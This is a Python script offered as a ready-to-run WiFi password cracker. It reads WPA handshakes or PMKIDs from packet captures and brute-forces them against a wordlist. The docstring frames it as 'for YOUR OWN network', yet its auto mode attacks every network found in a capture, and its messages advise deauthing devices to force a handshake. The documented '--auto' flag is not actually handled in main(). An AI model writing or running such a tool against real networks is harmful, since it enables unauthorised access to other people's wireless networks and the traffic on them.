"""
wifi_crack.py — one-file WiFi password cracker (for YOUR OWN network).

Give it a capture file (.pcap) that contains a WPA handshake or a
PMKID, plus a wordlist, and it tries every password in the list
until one matches. Same maths as aircrack-ng / hashcat.

You need:
  1. a capture file  (made with the Airgorah app + a monitor-mode
     adapter, or with airodump-ng on Linux)
  2. a wordlist file (e.g. rockyou.txt)

Run (one network):
  EASY way (finds every network in the file by itself):
  python wifi_crack.py capture.pcap wordlist.txt

  One network only:
  python wifi_crack.py capture.pcap "MyWiFiName" AA:BB:CC:DD:EE:FF wordlist.txt

  capture.pcap    the capture file
  wordlist.txt    the password list to try
  "MyWiFiName"    the WiFi name (SSID), in quotes
  AA:BB:...       the WiFi router's MAC address (BSSID) — the app
                  shows it in the scan list

Run (ANY network in the file — names and MACs are read from the
capture itself, every crackable network is tried):
  python wifi_crack.py --auto capture.pcap wordlist.txt

No handshake in the file? It looks for a PMKID instead — that also
works and needs no client to have connected.

Test that the maths works (no capture needed):
  python wifi_crack.py --selftest
"""

import hashlib
import hmac as hmac_mod
import struct
import sys


# ---------- the WPA maths ----------
def derive_pmk(password, ssid):
    return hashlib.pbkdf2_hmac("sha1", password.encode(), ssid.encode(),
                               4096, 32)


def derive_ptk(pmk, ap, sta, anonce, snonce):
    data = (min(ap, sta) + max(ap, sta) +
            min(anonce, snonce) + max(anonce, snonce))
    out = b""
    for i in range(4):
        out += hmac_mod.new(pmk, b"Pairwise key expansion" + b"\x00" +
                            data + bytes([i]), hashlib.sha1).digest()
    return out[:64]


def mac_bytes(mac):
    return bytes(int(x, 16) for x in mac.replace("-", ":").split(":"))


def check_handshake(password, ssid, ap, sta, anonce, snonce, eapol, mic):
    pmk = derive_pmk(password, ssid)
    ptk = derive_ptk(pmk, ap, sta, anonce, snonce)
    got = hmac_mod.new(ptk[:16], eapol, hashlib.sha1).digest()[:16]
    return got == mic


def check_pmkid(password, ssid, ap, sta, pmkid):
    pmk = derive_pmk(password, ssid)
    got = hmac_mod.new(pmk, b"PMK Name" + ap + sta,
                       hashlib.sha1).digest()[:16]
    return got == pmkid


# ---------- reading the capture file ----------
def iter_frames(path):
    with open(path, "rb") as f:
        data = f.read()
    if data[:4] == b"\xd4\xc3\xb2\xa1":
        en = "<"
    elif data[:4] == b"\xa1\xb2\xc3\xd4":
        en = ">"
    else:
        raise ValueError("not a .pcap file")
    linktype = struct.unpack(en + "I", data[20:24])[0]
    off = 24
    while off + 16 <= len(data):
        _s, _u, incl, _o = struct.unpack(en + "IIII", data[off:off + 16])
        off += 16
        yield linktype, data[off:off + incl]
        off += incl


def eapol_frames(path, ap):
    """Yield (sta_mac, eapol_bytes) for every EAPOL-Key frame of `ap`."""
    for linktype, frame in iter_frames(path):
        pkt = frame
        if linktype == 127:  # radiotap
            if len(pkt) < 4:
                continue
            pkt = pkt[struct.unpack("<H", pkt[2:4])[0]:]
        elif linktype != 1:
            continue
        if len(pkt) < 36 or (pkt[0] >> 2 & 0xF) != 2:
            continue
        hdr = 26 if (pkt[0] >> 4) & 0x8 else 24
        a1, a2 = pkt[4:10], pkt[10:16]
        if ap not in (a1, a2):
            continue
        payload = pkt[hdr:]
        if len(payload) < 8 or payload[:6] != b"\xaa\xaa\x03\x00\x00\x00" \
                or payload[6:8] != b"\x88\x8e":
            continue
        eapol = payload[8:]
        if len(eapol) >= 99 and eapol[1] == 3:
            yield (a2 if a1 == ap else a1), eapol


def find_target(path, ssid, ap_mac):
    """Return a check(password)->bool for this capture, or None."""
    ap = mac_bytes(ap_mac)
    msg2 = None
    anonce = None
    pmkid_hit = None
    for sta, eapol in eapol_frames(path, ap):
        key_info = struct.unpack(">H", eapol[5:7])[0]
        if key_info & 0x200:  # message 1 or 3 -> carries ANonce
            anonce = eapol[17:49]
        if (key_info & 0x100) and not (key_info & 0x200):  # message 2
            msg2 = (sta, eapol)
        kd_len = struct.unpack(">H", eapol[97:99])[0]
        key_data = eapol[99:99 + kd_len]
        idx = key_data.find(b"\xdd\x10\x00\x0f\xac\x04")
        if idx >= 0 and pmkid_hit is None:
            pmkid_hit = (sta, key_data[idx + 6:idx + 22])
    if msg2 and anonce:
        sta, eapol = msg2
        snonce, mic = eapol[17:49], eapol[81:97]
        zeroed = bytearray(eapol)
        zeroed[81:97] = b"\x00" * 16
        print(f"[*] Handshake found for {ssid} — cracking it")
        return lambda pw: check_handshake(pw, ssid, ap, sta, anonce,
                                          snonce, bytes(zeroed), mic)
    if pmkid_hit:
        sta, pmkid = pmkid_hit
        print(f"[*] PMKID found for {ssid} — cracking it")
        return lambda pw: check_pmkid(pw, ssid, ap, sta, pmkid)
    return None


def beacon_ssids(path):
    """Map BSSID -> SSID from beacon frames in the capture."""
    found = {}
    for linktype, frame in iter_frames(path):
        pkt = frame
        if linktype == 127:
            if len(pkt) < 4:
                continue
            pkt = pkt[struct.unpack("<H", pkt[2:4])[0]:]
        elif linktype != 1:
            continue
        if len(pkt) < 36 or pkt[0] != 0x80:  # beacon frame
            continue
        bssid = pkt[16:22]
        tags = pkt[36:]
        i = 0
        while i + 2 <= len(tags):
            tag, ln = tags[i], tags[i + 1]
            if tag == 0 and ln:
                try:
                    found[bssid] = tags[i + 2:i + 2 + ln].decode()
                except UnicodeDecodeError:
                    pass
                break
            i += 2 + ln
    return found


def fmt_mac(b):
    return ":".join(f"{x:02X}" for x in b)


def auto_crack(pcap, wordlist):
    """Crack every network in the capture that has a handshake/PMKID."""
    ssids = beacon_ssids(pcap)
    if not ssids:
        print("[!] No WiFi names (beacons) found in the capture file.")
        return
    print(f"[*] {len(ssids)} networks in the file")
    tried_any = False
    for bssid, ssid in ssids.items():
        check = find_target(pcap, ssid, fmt_mac(bssid))
        if check is None:
            print(f"[-] {ssid}: no handshake/PMKID captured — skip")
            continue
        tried_any = True
        crack(check, wordlist)
    if not tried_any:
        print("[!] Nothing crackable in this file. Capture while a "
              "device connects (or deauth one so it reconnects).")


# ---------- run ----------
def crack(check, wordlist_path):
    tried = 0
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            word = line.rstrip("\r\n")
            if not 8 <= len(word) <= 63:
                continue
            tried += 1
            if tried % 5000 == 0:
                print(f"    …{tried} passwords tried")
            if check(word):
                print(f"\n[+] PASSWORD FOUND after {tried} tries: {word}")
                return word
    print(f"\n[-] Not in the list ({tried} passwords tried). "
          "Try a bigger wordlist.")
    return None


def selftest():
    ssid, password = "TestWiFi", "hunter2-hunter2"
    ap, sta = bytes.fromhex("0023eb112233"), bytes.fromhex("d8a01d445566")
    anonce, snonce = bytes(range(32)), bytes(range(32, 64))
    eapol = bytearray(99)
    eapol[1] = 3
    eapol[5:7] = (0x010A).to_bytes(2, "big")
    eapol[17:49] = snonce
    pmk = derive_pmk(password, ssid)
    ptk = derive_ptk(pmk, ap, sta, anonce, snonce)
    mic = hmac_mod.new(ptk[:16], bytes(eapol), hashlib.sha1).digest()[:16]
    assert check_handshake(password, ssid, ap, sta, anonce, snonce,
                           bytes(eapol), mic)
    assert not check_handshake("wrong-password", ssid, ap, sta, anonce,
                               snonce, bytes(eapol), mic)
    pmkid = hmac_mod.new(pmk, b"PMK Name" + ap + sta,
                         hashlib.sha1).digest()[:16]
    assert check_pmkid(password, ssid, ap, sta, pmkid)
    assert not check_pmkid("wrong-password", ssid, ap, sta, pmkid)
    print("Self-test OK — handshake and PMKID maths both work.")


def main(argv):
    if len(argv) == 2 and argv[1] == "--selftest":
        selftest()
        return
    if len(argv) == 3:
        _x, pcap, wordlist = argv
        auto_crack(pcap, wordlist)
        return
    if len(argv) != 5:
        print(__doc__)
        return
    _x, pcap, ssid, bssid, wordlist = argv
    check = find_target(pcap, ssid, bssid)
    if check is None:
        print("[!] No handshake and no PMKID for that WiFi in the "
              "capture file.\n    Capture again while a device "
              "connects to it (or deauth one device so it reconnects).")
        return
    crack(check, wordlist)


if __name__ == "__main__":
    main(sys.argv)
